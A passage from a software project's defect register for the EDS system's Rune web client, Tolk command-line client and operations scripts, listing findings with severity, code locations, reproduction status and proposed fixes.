- Reproduction: Not reproduced here. Run the click test and read the line of the step "On a desktop, resized" (header and page overflow at 761 and 800 px), or open a room with every feature and narrow the window.
- To close it: Let the header tabs wrap or collapse into a menu before the width runs out, or give the narrow window a smaller minimum; make the click step fail on an overflow of the header or the page (today it prints it).

#### R10-RUNE-5: Move out of a chamber into a plain room has no confirmation, while the note for Copy decided one

- Severity: Medium; read in the code again by the coordinator
- Scope: Rune; relevance: Owner decision
- Where: eds-quarkus/src/main/webui/src/components/file-actions.ts :150-175 (the move dialog calls `moveToRoom` at once); media.ts :147-190 (`moveToRoom`: reveals and stores the file in the other room); accessories/design/tickets/rune/R-COPY-1.md, Q1
- What: Moving a file from a chamber to a plain room reads it, decrypts it and stores it in clear in the other room: the file leaves the end-to-end protection, and the original is deleted. Rune asks for nothing before it (the submit of the dialog runs `moveToRoom`); the only confirmation in that file is for a delete. The Copy note (R-COPY-1, Q1) decided "chamber to plain room: allowed after a confirm dialog (names both rooms and the file, Cancel is the default button)". Copy is built since 2026-12-13 (R-COPY-1, merged 23dc9b6e) and has its confirm (`copyToRoom` refuses a chamber source into a plain room unless `confirmed`; `components/copy-dialog.ts`); Move did not get one, so Move is the one path which does this without asking. Checked by us in the code again on 2026-12-13 (file-actions.ts :171-175 calls `moveToRoom` with no confirm). The row is open.
- Reproduction: Read in the code. Not run: move a file of a chamber to a plain room.
- To close it: The same confirm dialog Copy has now (names both rooms and the file, Cancel the default), for a move from a chamber to a room, enforced in `moveToRoom` itself as `copyToRoom` does; the owner confirms that Move follows the rule decided for Copy.

#### R9-RUNE-7: The end of a Session: `sessionEnded()` is not bound to the Session which ended, the socket's retry does not look at a logout, a logout keeps screen and keys until the stone answers, and the state of the notifications outlives it

- Severity: Low; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/session.ts :116-123, :144-154, :173; socket.ts :79-85; account.ts :156-169; e2e/identity.ts :63-154; notifications.ts :25-26, :108-116
- What: (a) After a lost connection the retry timer (up to 30 s) calls `connect()` without a look at the Session: after a logout it sends AUTH with no token, the stone closes with 1008 and `sessionEnded()` draws the login form anew (what is being typed is gone) and, if a login ended meanwhile, removes that new Session; any late 401 of the account before does the same, and a change of the passphrase races the 1008 of the old Session against the new login (running downloads are dropped). (b) `eds-logout`, which takes the app down and forgets keys and rooms, is sent after the awaited end of the downloads (up to 15 s) and the logout request, which has no timeout: on a hanging connection decrypted content stays on the screen and the room keys in memory. (c) `loadKeys`, `createKeys` and `unlockKeys` do not look at the Session after their awaits: a late answer for account A after a change to B in the same tab leaves A's key pair in place for B (plausible; it needs a logout and a login inside one request). (d) The unread counts and names are never emptied, so the next account of the tab starts with the count of the one before in the title; the handler of a click on a notification points at the first, detached list of rooms; a message still being decrypted at the logout can raise a notification afterwards.
- Reproduction: Not run.
- To close it: (a) pass the token which ended and ignore the call when the current one differs; look at the Session when the timer fires; (b) send the event first, then clean up, with a short timeout on the logout; (c) compare the member after each await; (d) a `stopNotifications()` when the app is taken down.

#### R9-RUNE-8: Rune can not claim a new stone: it has no field for the claim code

- Severity: Low; read in the code again by the coordinator
- Scope: Rune; relevance: Owner decision
- Where: eds-quarkus/src/main/webui/src/ (no `claimCode` in any source of Rune); accessories/design/RUNE.md :1246-1259 ("Rune is not changed yet"); ClaimCode.java
- What: A stone which is no test stone needs the claim code for its first account. The first account of a production stone can therefore be made by Tolk, the `stone` script or `eds.sh masterkey load` only; "just open a browser" (the website) does not hold for the first step.
- Reproduction: Open Rune on a fresh stone with a database URL.
- To close it: The optional field under the passphrase which RUNE.md describes, or a sentence where Rune's first run is described.

#### R9-RUNE-9: A drag from another page posts a message or moves a file without a question

- Severity: Low; plausible: the logic was traced, the effect not shown
- Scope: Rune; relevance: Accept (proposal)
- Where: eds-quarkus/src/main/webui/src/components/chat-pane.ts :191-200; components/files.ts :266-281
- What: The drop handlers trust `application/x-rune-data` and `application/x-rune-name` of any source: a drag from a hostile page onto the chat sends a message with the attacker's text and file id, a drop on a folder calls `putDataById` for an id of the attacker's choice. It needs a browser which passes such types between origins and a deliberate drag.
- Reproduction: Not run.
- To close it: A random mark of the page set at `dragstart` and asked for at the drop.

#### R10-RUNE-1: Rune sets `progress.recovered = true` before it keeps the new recovery code: if showing the code throws, the Member never sees it

- Severity: Low; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/account.ts :219-220 (`recoverAccount`)
- What: Found in a fix-batch review (batch2-review M2) and never entered; the code is unchanged. The stone has burned the old code and issued a new one; the answer holds the only copy.
- Reproduction: Read in the code (2026-12-12); not run.
- To close it: Keep the code first (`keepIssued`), then mark the step done; a test with a throwing `keep`.

#### R10-RUNE-4: On a phone (390 px) the Documents pane overflows sideways: the editor runs off the right edge and the head buttons are cut

- Severity: Low; plausible: the logic was traced, the effect not shown
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/components/document-pane.ts and the styles of the pane; the header tabs
- What: Seen once in a screenshot by the rails implementer at 390 px: the editor runs off the right edge, the buttons of the pane head are cut (the Save button shows as "S..."), the header tabs wrap and "Calenda" is cut. Not traced, not compared with before the rails, and not reproduced by the reviewer.
- Reproduction: Not reproduced. Open a room with documents at 390 px, open a document in the pane.
- To close it: Trace it (the rails, the pane or the earlier layout), compare with the tree before the rails; make the pane and its head fit the width, with a click-test step at 390 px.

#### R10-RUNE-6: messages.json says file names are limited to 75 characters, which the stone does not (512), and its pattern misses the message for a copy and for a moved object

- Severity: Low; read in the code again by the coordinator
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/messages.json :28 and i18n/de.json :258; the copies in eds-cli/internal/i18n/rune/messages.json :28 and de.json :256; eds-api Constants.MAX_DATA_NAME_LENGTH (512); ProcessDataRequest.java :391-408
- What: The pattern `The (new )?name of (the new )?(the )?Data Object is invalid` answers "The name is empty or too long (at most 75 characters)." A file name takes 512 characters (`Constants.MAX_DATA_NAME_LENGTH`, the column and the request check), so the text is wrong (R-COPY-1 found the same: the 75 is a Rune choice for the new-document field only). The pattern does not match "The name of the copy is invalid." (a copy) nor "The new name of the moved Data Object is invalid." (a move: "moved" stands before Data Object), so those reach the person in the stone's words. The Rune and Tolk copies of messages.json are identical (checked by diff); German is in both de.json.
- Reproduction: Read in the files and the requests. Not run.
- To close it: Say 512 (or no number), add the copy and the moved-object messages to the pattern, in messages.json and de.json of Rune, then regenerate the Tolk copies.

#### R10-RUNE-7: Changing the ask pace, or closing the dialog, while a status round is in flight starts a second polling chain which never stops

- Severity: Low; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/stones-window.ts :195-211, :250-253
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (RUNE1): the requests for status keys double and compound with each change of the pace.
- Reproduction: Not run.
- Status (2026-12-13): reported by the Mistral review (RUNE1, Low, reasoned), not yet verified by us (not read for this row).
- To close it: One owner of the re-arm (a generation counter or a `while (!closed)` loop); a test.

#### R10-RUNE-8: MISS of R-DOCS-1: the cost gate of vector V42 (500 ms and 100 MB for a merge of a 260,000-line fence) fails on ordinary hardware, and, being part of `npm run build`, fails the whole Maven build of Rune with no defect of the product

- Severity: Low; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap (a miss)
- Where: eds-quarkus/src/main/webui/scripts/documents-merge-checks.ts :441 (`took < 500`), :435-442; scripts/test-documents.ts :23, :980; package.json "build"
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (RUNE2). The merge itself is correct every time; the budget is a timing assertion in a build which is not a benchmark machine. Caused by: d0f90a7c (the gate, 2026-12-12) by our `git blame`; the review names ba195821 (2026-12-13).
- Reproduction: Four runs of 818 to 884 ms on the reviewer's machine; not run by us.
- Status (2026-12-13): reported by the Mistral review (RUNE2, Low, "confirmed by run": 818 to 884 ms in 4 of 4 runs on its machine, the heap once 94 of 100 MB), confirmed by us in the code that the gate is part of the build (read; not run, the machine is busy): `documents-merge-checks.ts` :441 asserts `took < 500` and `heap < 100`, `test-documents.ts` :980 calls `mergeChecks`, and `npm run build` runs `test-documents.ts` before `vite build`. A MISS of the R-DOCS-1 change. Where we differ from the review: it names ba195821 as the cause; by `git blame` the gate line (V42, "under 500 ms and 100 MB") is from d0f90a7c ("R-DOCS-1 (7): the merge of two versions of a document, by hunks", 2026-12-12), and ba195821 (2026-12-13) added other checks to the same file; whether ba195821 made the merge slower we did not measure.
- To close it: Report the cost and do not gate on it, or budget a ratio against a baseline measured in the same run so that only a real regression fails; keep the correctness assertions. Then `npm run build` is green on any machine.

#### R10-RUNE-9: "New folder" (and the renames of a file and of a room) use the blocking `prompt()`: where a browser suppresses it nothing happens, and no name rule is shown

- Severity: Low; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/components/files.ts :366; chat-pane.ts :485; file-actions.ts :58; circles.ts :124
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (RUNE5) named the new folder of the files pane; we found three more calls.
- Reproduction: Read.
- Status (2026-12-13): reported by the Mistral review (RUNE5, Low, reasoned: "New folder" uses a blocking `window.prompt()` and shows no name rules), confirmed by us in the code and found wider (read): `prompt(` is used in `components/files.ts` :366 (new folder), `components/chat-pane.ts` :485 (new folder), `components/file-actions.ts` :58 (rename a file) and `components/circles.ts` :124 (rename a room); the others show no name rules either. Not run.
- To close it: Use the existing `formDialog` as `newDocument` does, with the name rules.

#### R9-RUNE-10: Small items of Rune

- Severity: Info; traced by the reviewer
- Scope: Rune; relevance: Fix if cheap
- Where: eds-quarkus/src/main/webui/src/main.ts :89, account-settings.ts :68-72; components/plans-pane.ts :238-243; components/chat-pane.ts :112, :732, :841-845; components/circles.ts :291; chat.ts :112; e2e/names.ts :49-57; stones.ts :21-30; e2e/convention.ts :430-438; components/location-pane.ts
- What: (a) If `myAccount()` fails at the login the app starts with the copy of the browser: one whose account says "not shown online" is shown online on a fresh or shared device (plausible). (b) "Put into the calendar" writes an entry for nobody as the kind `event` and finds the earlier one by the substring `UID:plan-`. (c) Literals which are not translated (`someone`, `an earlier message`, `a deleted message`, `unread messages`, `Rune invitation`); the own messages are marked "You", as is an account of that name. (d) Receipts are read with a limit of 200. (e) Years 0 to 99 are read as 1900 to 1999. (f) The Location pane, its open select too, is built anew at every fix. (g) The object URL of a preview is revoked on `load` only. (h) A plain name in a chamber is shown as a decrypted one is (files and entries are marked or refused). (i) The status keys of other stones stay in `localStorage` in clear over a logout (WEB-3). (j) Room keys are bytes in memory and not wiped by `forgetRooms`; a `version` above 2^32 wraps in the content header (only an administrator sets it; the same in Tolk, e2e.go :629).
- Reproduction: Not run.
- To close it: Each is a line or two.

#### R9-TOLK-9: Tolk as it is built does more than its three tasks and less than the third: what is outside them, and what is missing

- Severity: Medium; read briefly by the coordinator, not reviewed
- Scope: Tolk; relevance: Decided (owner, 2026-12-10): three tasks; files only
- Where: eds-cli/internal/commands (chamber.go, chat.go, features.go, featureuse.go, plan.go, recovery.go, rooms.go; files.go, transfer.go; status.go; settings.go, account.go); eds-cli/internal (e2e, chat, features, qr, tui, service/chamber.go, service/device.go); client/api.go :571-579 (`Settings`, `ChangeSettings`); accessories/design/TOLK.md (Goals; "Rooms and chambers" :754; "Features" :842; "Presence and calls" :915)
- What: Measured against the three tasks. **Outside them:** everything of a room which is not its files (making and administering rooms, members, trust levels, invitations and their QR code, `rooms.go` beyond what a file command needs to name where a file lies), the chamber code (the `e2e` package, `service/chamber.go` and `device.go`, `key create / accept / unlock`, `room new --chamber`, the device memory), the chat (`tolk chat`, the chat pane of the TUI), the features (calendar, plans, location, calls and presence), the QR code and the invitation flows, and the account acts which belong to them. Most Tolk rows of this file lie in that code: R9-E2E-1 to R9-E2E-5 (the halves of Tolk), R9-TOLK-2, parts of R9-TOLK-5 and R9-TOLK-8, NAMES-CHAMBER-1, F4-3, F4-4, ACCESS-1c, TEST-1 (the TUI). **Task 1, files:** built (send, get with continue, ls, mkdir, mv, cp, rm, pipes, several stones, JSON, exit codes); its open rows are R9-TOLK-1, R9-TOLK-3, R9-TOLK-4, R9-TOLK-6, CLI-2, T2-1, AUTHZ4-9. **Task 2, monitoring:** built as `tolk status` with `--watch`, status keys and a view of several stones (`internal/status`); it was not reviewed in round 9 and never ran against two real stones (TOLK.md :1070-1072). **Task 3, configuring:** Tolk can read and change the settings of a stone (`Settings`, `ChangeSettings`, the settings screen of the TUI); nothing in it gives a hint for a value which needs the container (`EDS_DB_POOL_SIZE` and the stream limits which must stay below it: R9-HTTP-2), and nothing compares the configuration of a stone, or of several stones on one database, for values which do not fit together (a different next MasterKey source: TOPIC6-6; trusted-proxy lists: OPS4-4; the claim of R9-HTTP-1). Read briefly by the coordinator, not reviewed.
- Reproduction: Read in the tree.
- Owner (2026-12-10): Tolk and, in essence, Rune are early proofs of concept, made to find what the stone lacked. Tolk has three tasks and no others: (1) files from the command line, so that files are shared between computers; (2) monitoring: the state of each stone the administrator looks after; (3) configuring: set what can be set through the stone, give hints for what needs the container (the pool of database connections), and find configuration which does not fit together. Tolk works with neither rooms nor chambers and with no features: it has access to the regular files which are saved, and that is all. How Tolk is to support end-to-end encryption is open: there is no design for it yet.
- Step one done (ticket T0, 2026-12-11): `TOLK.md` has the three tasks as its goals and a binding list "Not in Tolk"; what is being removed is marked in it with the tickets T1 to T4. The code is not touched yet: T1 (Tolk refuses a chamber) to T9 are open. Step done (ticket T3, 2026-12-11): the chat, features, calls, presence and TUI-model items of its list are done; the rooms and account items stay for T4. Step done (ticket T4, 2026-12-11): the rooms, members, trust levels, invitations, QR and account acts are deleted; open: the stones view (T7), the hints (T8) and the path prefix (T6). Step done (ticket T7, 2026-12-11): task 2, the monitoring view: `tolk monitor` is built (a full-screen stones view, one ask in flight per stone, goldens at 100x30); what the owner must still judge is the look on a real terminal with two real stones (criterion 24). Open: the hints and settings in the view (T8) and the path prefix (T6). Step done (ticket T8, 2026-12-11): task 3, configuring: the stones view shows the settings of a stone, changes them (admin login asked at the first change, a confirm per change), shows container hints and four per-stone mismatch rules; the gate drives the real `stone settings`/`stone set` against a real stone (not the typed-login path, which only the fake covers). Step done (ticket T6a, 2026-12-11): the path prefix by room name is exact (decision 4); open: T6b to T6h (the other file rows). Step done (ticket T6b, 2026-12-11): R9-TOLK-6 closes (`--` ends the flags). Step done (ticket T6c, 2026-12-11): R9-TOLK-3 closes (a download is continued only into its own private part). The Windows check is a look at the path (Lstat), not an open without following; owner and link count are not checked there.
- To close it: Write the three tasks into TOLK.md as its goals, with "not in Tolk": rooms and their administration, chambers, chat, features, calls. Take the code outside them out of Tolk (or park it on a branch); until there is a design for end-to-end encryption in Tolk, Tolk refuses a chamber and its files. The rows named above then close or shrink. To settle with it: files are stored in a room (a Circle), so how a file command names where a file lies without Tolk "working with rooms" (the names of the rooms the account is in, read only, is the least it needs). The design of end-to-end encryption for Tolk is a topic of its own, with R9-E2E-3 and R9-E2E-4 as its input. Design the third task: which settings Tolk sets, which it only explains (the pool and what hangs on it), and the checks for configuration which does not fit together.

#### R9-TOLK-4: Acts which can not be undone answer their own question with yes whenever the standard output is no terminal

- Severity: Low; traced by the reviewer
- Scope: Tolk; relevance: Owner decision
- Where: eds-cli/internal/commands/targets.go :227-230 (`confirm`); env.go :87-89 (`interactive` needs stdin and stdout to be terminals)
- What: `tolk rm room/x | tee log`, `tolk user rm bob > out`, `tolk leave ...` and `tolk recovery --remove | cat` at a terminal ask nothing: the question goes to stderr and reads stdin, the standard output has no part in it. That scripts are never asked is documented; `get` does the opposite and refuses to overwrite without `--force`.
- Reproduction: Read in the code.
- Step done (ticket T4, 2026-12-11): `user rm`, `leave` and `recovery --remove` are deleted; `rm` stays and is the owner's decision alone.
- To close it: Decide by stdin and stderr; where nobody can be asked, `rm`, `user rm`, `leave` and `recovery --remove` need `--yes`.

#### R9-TOLK-5: The container and the agent: a change of the container is read, changed and written without a lock; two logins at once leave an agent which keeps the open container after `tolk logout`; Sessions stay alive on the stone

- Severity: Low; traced by the reviewer
- Scope: Tolk; relevance: Fix if cheap
- Where: eds-cli/internal/commands/stones.go :192-217 (`change`), :204; commands/container.go :80-95; commands/account.go :357-370; config/config.go :264-275; agent/agent.go :87-95, :145-190, :211-217, :226-248; agent/spawn.go :95-97; commands/targets.go :35
- What: (a) `change()` opens a copy, may wait minutes at a prompt or a request, and writes its copy back: `tolk accept` waiting at a prompt while `tolk key create` or `register stone` ends in another terminal removes the new stone, passphrase or account key (with R9-E2E-5 (e) that can be the only copy of the chamber keys); `file.Container` is used without the nil check, a panic if the file was replaced meanwhile. Found by both Tolk reviewers. (b) `tolk passphrase` changes the passphrase on the stone first and keeps the new one only if the seal and the save work: with `--passphrase-stdin` from a generator a failed save locks the account out unless it has a recovery code. (c) A `config.json` whose nonce is not 12 bytes makes `gcm.Open` panic (reproduced by the reviewer), and the iterations have no upper bound. (d) The start of the agent is ping, remove, bind without a lock: of two `tolk login` at once the second removes the socket of the first, which keeps the decrypted container in memory out of reach, for ever without `--lifetime`; `tolk logout` stops the other and says "the container is locked". (e) The agent holds its one mutex over the login at the stone: a slow stone stalls every other request, `ping` and so every command, for up to 60 s. (f) `Stop()` logs out without the decision for plain http, the `load` operation drops tokens of changed or removed stones without a logout, one 15 s deadline covers all stones in a row, and only SIGINT is handled: the Session stays valid on the stone in each case.
- Reproduction: (c) reproduced by the reviewer; the races not.
- Step done (ticket T4, 2026-12-11): a (`tolk accept` waiting at a prompt) is gone and b (`tolk passphrase`) is deleted; `register stone` and `update` stay as the writers of the container; c to f stay. Step done (ticket T6h, 2026-12-11): c (the nonce length and the iterations of a container) is fixed: a nonce which is not 12 bytes and more than 10 million iterations are refused before the key is derived; a, b are gone; d to f stay (not file rows).
- To close it: A lock on the configuration for the whole change (or compare the sealed blob before the write); say after a failed save that the stone has the new passphrase; check the nonce and cap the iterations; a lock file for the life of the agent; log in outside the mutex; log out in `load` and on SIGTERM.

#### R9-TOLK-7: A stone or a proxy which stalls can hang Tolk: WebSocket writes have no deadline, the CONNECT to a proxy does not follow its context, and the paging loops trust the stone

- Severity: Low; traced by the reviewer
- Scope: Tolk; relevance: Accept (proposal)
- Where: eds-cli/internal/ws/ws.go :243-258, :380-418, :453-456, :527-534; client/api.go :521-540 (`List`); client/features.go (`AllEntries`); socket/socket.go :339-354 (`All`)
- What: (a) A stone which sends pings and stops reading blocks the pong inside `writeFrame` with the mutex held, and `Close()` needs the same mutex, so the client can not end. (b) The write and the read of the CONNECT to the proxy have no deadline; a `socks5://` proxy of the environment is spoken to as an HTTP proxy, so the chat fails where REST works; a proxy setting which can not be read falls back to a direct connection without a word (see T2-1); there is no pong timeout and no read deadline. (c) A stone whose `Records` never match or whose pages are always full makes the client loop and grow until it is killed; the 101 answer and the request to the agent are not bounded either.
- Reproduction: Not run.
- Step done (ticket T3, 2026-12-11): a (the WebSocket writes and closes) is closed: `internal/socket`, `internal/ws` and the loop of `AllEntries` are deleted; the CONNECT to a proxy and the paging loop of `List` stay.
- To close it: A write deadline per frame and a close of the connection when the lock can not be had; the deadline of the context before the CONNECT; refuse or support SOCKS; cap the pages and ask for positions which rise.

#### R9-TOLK-11: Tolk keeps a copy of Rune's German catalog which has drifted: `TestCopiesMatchRune` fails

- Severity: Low; read in the code again by the coordinator
- Scope: Tolk; relevance: Fix if cheap
- Where: eds-cli/internal/i18n/rune/de.json against eds-quarkus/src/main/webui/src/i18n/de.json (differ from line 923 on 1a3fecd0)
- What: The test which says the two files must match fails on the tree as it was before R9-HTTP-1, so it was not caused by the work of 2026-12-11; nothing in the gate runs that Go test.
- Reproduction: `nice -n 19 env GOMAXPROCS=2 go test ./internal/i18n/rune` in eds-cli.
- To close it: Run the generator (`go generate`) and commit the copy; run that package in the gate.

#### R9-TOLK-8: Small items of Tolk

- Severity: Info; traced by the reviewer
- Scope: Tolk; relevance: Fix if cheap
- Where: eds-cli/internal/safefile/safefile.go :256-263; cmd/tolk/main.go :28-33; commands/container.go :107, :132; commands/transfer.go :226, :320-338, :437, :469-470, :558; e2e/e2e.go :553, :629; secureurl; service/chamber.go :111-121, stone.go :176-188; socket/socket.go :193-216; address/address.go :58; ws/ws.go; clean; eds-cli/build.sh :44-51
- What: (a) `TOLK_MAX_DOWNLOAD=nan` or `--max-size nan` means "no limit" and `1e-5` a limit of 0 bytes (reproduced). (b) Ctrl+C at a passphrase prompt of `init`, `login` or `register` ends Tolk with the echo off; in commands which hold the signal it does nothing until Enter. (c) `login --lifetime -5m` is "until logout" without an error. (d) `c.note(i18n.T(...))` passes text which is formatted already as the format: a `%` in a file name prints `%!d(MISSING)`. (e) The fan-out reads the whole pipe after every upload has failed; a chamber file is downloaded whole before the missing key is found. (f) `Atoi` errors ignored and the key version cut to 32 bits in the content header; a number such as `1e999` in `circleKey` is a chamber to Rune and not to Tolk (reasoned, not run). (g) `secureurl.Allow` in the agent only grows. (h) `keys.memberID`, the token and the lists of rooms and users are read and written without a lock beside a chat goroutine (the race detector was silent in the tests). (i) A request which registers between a clean close and `close(done)` waits for its context. (j) A path ending in an escaped backslash and a slash is refused. (k) Close codes are not checked and a second close frame can be sent. (l) No secret is wiped in memory and `protectMemory` does nothing on macOS and Windows. (m) Zero-width and filler characters pass `clean` (look-alikes only, no control of the terminal). (n) `build.sh`: no `-buildvcs=false`, `GOFLAGS` and `GOTOOLCHAIN` inherited, `SHA256SUMS` left out in silence when no tool for it exists, nothing signed; bash completion runs the path typed. (o) `remove stone` leaves `device-<hex>.bin`. (p) `tolk about` (service/rune.go :142) still says a chamber does not hide file names. (q) `TestTheAgentTakesTheDecisionOfTheRequestNotItsEnvironment` (agent/allowhttp_test.go :55) fails with HTTP 403 when `HTTP_PROXY` is set in the environment of the run, as its request to `http://0.0.0.0:<port>` then goes through that proxy; it passes without the variables (seen by the coordinator on 2026-12-10).
- Reproduction: (a) reproduced by the reviewer.
- Step done (ticket T3, 2026-12-11): the items which cite `socket/socket.go`, the TUI and `e2e` are closed with the deleted code; the rest stays. Step done (ticket T4, 2026-12-11): p (`tolk about`) closes with the command; the rest stays. Step done (ticket T6a, 2026-12-11): item j (the name-or-id lookup) closes with R9-TOLK-1. Step done (ticket T6b, 2026-12-11): a (`--max-size nan` and fractions of a byte) and d (a `%` in a name in the 31 note sites) are fixed. Step done (ticket T6g, 2026-12-11): q (the HTTP_PROXY test fails with the variable set) is fixed by a TestMain in the agent tests. Step done (ticket T6h, 2026-12-11): c (a negative `login --lifetime`) is fixed, exit 2.
- To close it: Each is a line or two.

#### R9-OPS-1: `eds.sh` speaks plain HTTP to the stone only, so it can not start, see or key a stone which serves HTTPS, the setup RUNNING.md gives for it

- Severity: Medium; read in the code again by the coordinator
- Scope: Operations and build; relevance: On hold (owner, 2026-12-13: waits for Tolk)
- Where: eds.sh :398-402 (`edsVersion`), :1113-1135 (`waitForEds`), :1390 (`masterkey load`), :1426 (`masterkey rotate`), :1003 (passes `EDS_TLS_CERT` and `EDS_TLS_KEY` into the container); RUNNING.md :1225-1233, :1286
- What: Every request of `eds.sh` goes to `http://localhost:${PORT}`. With the certificate set the stone answers plain HTTP with 308 or 426, or has no plain port: `eds.sh start` prints dots for 60 s and ends with "EDS did not start within 60 seconds", the claim code of a new stone is not shown, `status` says the API does not answer, `masterkey load` and `rotate` refuse. It fails closed (nothing secret is sent in clear, it stops at the version request). `EDS_BIND=<address of the LAN>` breaks it the same way. The `stone` script has the logic (`baseUrl`, the pin, `apiPost`), `eds.sh` has none. **2026-12-13 (REVIEW_MISTRAL.md, TOLKOPS2 and TOLKOPS5, R10-OPS-1 and this row):** `eds.sh start` publishes host port 8443 whether or not HTTPS is set (eds.sh :985, read by us 2026-12-13: `-p "${BIND}:8443:8443"` is unconditional; `stone` publishes only with `EDS_TLS_CERT`), and `eds.sh` cannot talk to a TLS-only stone and misdiagnoses it ("did not start", "not responding", :636-639 and :1358), which is the content of this row. On hold with it (owner, 2026-12-13).
- Reproduction: Read in the code.
- To close it: Take `baseUrl`, `apiPost` and `localAddress` over from `stone`, or wait on the health port inside the container as `stone` does and say in RUNNING.md that `eds.sh masterkey` needs plain HTTP.

#### R9-OPS-2: The CI build is a weaker gate than the local one and can pass with nothing scanned; it never builds, tests or scans Tolk; its token is not restricted

- Severity: Medium; read in the code again by the coordinator
- Scope: Operations and build; relevance: On hold (owner, 2026-12-13: waits for Tolk)
- Where: .github/workflows/build.yml :8-9 (`permissions` commented out), :22, :28, :42, :46, :75, :105, :110-142; .circleci/config.yml; RUNNING.md :194-196 ("the same pass/fail rules as the CI Build"); eds.sh :742 (`sbomValidate`, `sbomReportOk`)
- What: (a) CI runs `grype --fail-on high` on whatever Syft wrote, with none of the checks of `eds.sh` (an SBOM with no components, or an image SBOM in which the libraries inside the uber-jar were not found, is green). (b) No job has `-Pcli`: no `go vet`, no `go test`, no SBOM of Tolk, the client which carries passphrases and chamber keys. (c) The two scanner actions fetch whatever release is current; all actions are on tags (OPS-5). (d) `permissions: contents: read` is commented out, so a push to the main branch runs third-party actions with the default scope of the token (which that is depends on the settings of the repository). (e) `.circleci/config.yml` is a second, weaker CI (a floating image, no SBOM, a fallback cache of `~/.m2`), and the badge of the README points at it. Sound: no secrets are used and the trigger is `pull_request`. **2026-12-13 (REVIEW_CODEX.md, release evidence and build controls, release judgment: Medium; and REVIEW_MISTRAL.md TOLKOPS6):** the release job is missing: `.github/workflows/build.yml` runs on pushes and pull requests to main or master only (read by us: a push to `feature/refactor` selects nothing) and runs the H2 build, the PostgreSQL and load profiles are manual (the review asks for a required release job or signed results for the exact candidate, with the number of cases actually executed per database, so that a class discovered with zero cases does not pass). `.grype.yaml` lists one Java and five Alpine exceptions; the review asks for the intended packages, an owner, a review date, an expiry and the image digest per entry, and the unfiltered report next to the policy result (not checked by us). Still present, read by us: `permissions:` commented out (build.yml :9-10), actions by tag, and the older `.circleci/config.yml`. Mistral TOLKOPS6 found the same residuals (also an unverified Node download, eds.sh :679, not checked by us). On hold (owner, 2026-12-13).
- Reproduction: Read in the files.
- To close it: Uncomment `permissions`; pin the actions and the scanners; run the `jq` checks in CI or call `./eds.sh build --sbom` there; a job with Go which runs `mvn -Pcli` and the Tolk scan; retire CircleCI or bring it level.

#### R10-OPS-3: A restore of the database reopens the stone with the access of the day of the backup: nothing in the runbook keeps it closed until revocations since then are reconciled

- Severity: Medium; traced by the reviewer
- Scope: Operations and build; relevance: Owner decision (Codex rated it High)
- Where: RUNNING.md :2344-2366, :2384-2387 (Restore, what comes back)
- What: REVIEW_CODEX.md (2026-12-13, a release and security review at c6266d99; its recommendation is "hold security sign-off"; its priorities are its own release judgment, not the rating of this file): the example goes from restoring the database to restarting the stone; a Member removed, a Session ended or a passphrase changed since the snapshot is back, which is accepted for the database holder in SECURITY.md (R5-CRYPTO-1) but is a duty for the operator who restores. It asks for an isolated restore phase: keep a restricted record of revocations outside the database, verify the backup and key version, reconcile membership and administrative changes, invalidate restored Sessions and download grants by the supported controls, coordinate account recovery, document what cannot be done and keep the stone isolated until then, record who approved the reopening; and a restore drill which shows that permitted users get their content and that access withdrawn since the snapshot stays withdrawn (a backup from before a key replacement and one taken during a migration; recovery time and the oldest recoverable backup).
- Reproduction: Read in RUNNING.md.
- Status (2026-12-13): raised by REVIEW_CODEX.md (item 3, "documented behavior with an operational gap", High by its release judgment); the gap is confirmed by us by reading (RUNNING.md, "Restore": the Sessions of that time are there again, a removed Member is a Member again, the passphrase and recovery code of that time are back; no step which keeps the stone closed until access is reconciled). Whether the review's remedy is needed for 2.0 is the owner's call. Not a defect of the code; no drill was run by the review or by us.
- To close it: The owner decides whether 2.0 needs the isolated restore phase in the runbook and a drill, or writes the limit. Not before the deployment questions are discussed (operational aspects are open).

#### R9-OPS-3: `eds-core` is compiled and unit-tested against Hibernate ORM 6.6.40 and shipped on 7.4.9

- Severity: Low; read in the code again by the coordinator
- Scope: Operations and build; relevance: Fix if cheap
- Where: pom.xml :106 (`version.hibernate-core` 6.6.40.Final, managed for all modules), :109-110 ("must match"), :116 (`version.hibernate-core.quarkus` 7.4.9.Final, used in eds-quarkus/pom.xml :35-39 only); eds-core/pom.xml :72 (`provided`)
- What: The DAO tests of `eds-core` (2156 of them) run on another major version than the one the stone runs on: a difference between the two shows up only in the `eds-quarkus` or FitNesse tests, or in production (R9-DATA-1 is of the kind which depends on it). The Maven SBOM lists 6.6.40, which is not shipped.
- Reproduction: Read in the poms.
- To close it: One property for both, or the Quarkus BOM in `eds-core`.

#### R9-OPS-4: The test stones of a build with tests listen on every interface, and need no claim code

- Severity: Low; traced by the reviewer
- Scope: Operations and build; relevance: Fix if cheap
- Where: eds-testing/src/test/java/net/haugr/eds/testing/fitnesse/FitNesseSuiteIT.java :82-94 (`java -jar`, `-Deds.test.stone=true`, port 18080, no host); eds-testing/src/test/java/net/haugr/eds/testing/load/TestStone.java :236-247, :303 (`--network host`; the claim code of the PostgreSQL variants as `-Deds.claim.code=` in the arguments)
- What: During `mvn install` or `./eds.sh build --test` (up to 30 minutes; hours for the load test) anyone in the network of the developer can claim the stone, fill its memory, have it fetch `https:` MasterKey sources or break the build. Only throwaway data is at risk; `flow-gate.sh` binds 127.0.0.1, so this is an oversight. The default host of Quarkus (0.0.0.0) is from the reviewer's knowledge; the launcher sets none (read).
- Reproduction: Not run.
- To close it: `-Dquarkus.http.host=127.0.0.1` in both launchers; the claim code through the environment.

#### R9-OPS-5: There is no way to make a release which can be repeated or checked, and the one in the pom probably no longer works

